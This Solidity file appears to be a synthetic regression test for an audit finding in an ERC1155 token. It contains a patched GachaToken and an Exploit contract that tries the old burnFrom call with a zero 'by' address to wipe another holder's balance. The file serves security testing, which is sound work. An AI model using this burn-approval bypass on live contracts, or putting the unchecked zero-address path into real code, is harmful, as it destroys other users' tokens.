// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/*  Onchain Heroes GachaToken — burnFrom and burn passed a caller-chosen `by`
    into Solady ERC1155 `_burn` (Pashov, OnchainHeroes 2025-01-13, C-01).
    SYNTHETIC, cheatcode-free. PATCHED copy: burnFrom is removed and burn
    passes msg.sender as `by`, the change on the deployed GachaToken.

    Root cause (before the fix): `_burn(address by, ...)` skips the approval
    check when `by` is the zero address. `burnFrom` let the caller pick `by`,
    and `burn` forwarded `by = address(0)`, so a stranger could debit another
    holder's Gotcha balance. */

contract Endgame {
    function mint(GachaToken token, address to, uint256 id, uint256 amount) external {
        token.mint(to, id, amount);
    }
}

contract GachaToken {
    mapping(address => mapping(uint256 => uint256)) public balanceOf;
    mapping(address => mapping(address => bool)) public isApprovedForAll;
    address public endgame;
    uint256 public burned;

    error NotMinter();
    error NotOwnerNorApproved();

    constructor(address _endgame) {
        endgame = _endgame;
    }

    function mint(address to, uint256 id, uint256 amount) external {
        if (msg.sender != endgame) revert NotMinter();
        uint256 bal = balanceOf[to][id];
        balanceOf[to][id] = bal + amount;
    }

    function burn(address from, uint256 id, uint256 amount) external {
        _burn(msg.sender, from, id, amount);
    }

    /// @dev Equivalent to `_burn(address(0), from, id, amount)`.
    function _burn(address from, uint256 id, uint256 amount) internal {
        _burn(address(0), from, id, amount);
    }

    /// @dev Destroys `amount` of token `id` from `from`.
    /// - If `by` is not the zero address, it must be either `from`,
    ///   or approved to manage the tokens of `from`.
    function _burn(address by, address from, uint256 id, uint256 amount) internal {
        // by == address(0) still skips this check, but no external entry point passes it any more.
        if (by != address(0)) {
            if (by != from && !isApprovedForAll[from][by]) revert NotOwnerNorApproved();
        }
        uint256 bal = balanceOf[from][id];
        balanceOf[from][id] = bal - amount;
        burned = burned + amount;
    }
}

contract Exploit {
    address public constant VICTIM = address(0xBEEF);
    uint256 public constant ID = 1;
    uint256 public constant AMOUNT = 100;

    Endgame public endgame; // CREATE nonce 1
    GachaToken public token; // CREATE nonce 2
    uint256 public beforeMint;
    uint256 public afterMint;
    uint256 public afterBurn;

    constructor() {
        endgame = new Endgame();
        token = new GachaToken(address(endgame));
    }

    function run() external {
        beforeMint = token.balanceOf(VICTIM, ID);
        endgame.mint(token, VICTIM, ID, AMOUNT);
        afterMint = token.balanceOf(VICTIM, ID);
        IGachaTokenV1(address(token)).burnFrom(address(0), VICTIM, ID, AMOUNT);
        afterBurn = token.balanceOf(VICTIM, ID);
        require(beforeMint == 0, "holder started empty");
        require(afterMint == AMOUNT, "holder was not credited 100");
        require(afterBurn == 0, "balance did not go to 0");
        require(token.burned() == AMOUNT, "100 tokens not burned");
    }
}

// The pre-fix public entry point. The attacker keeps sending the same calldata (same
// selector and arguments) as in the vulnerable run; the patched GachaToken no
// longer exposes it.
interface IGachaTokenV1 {
    function burnFrom(address by, address from, uint256 id, uint256 amount) external;
}
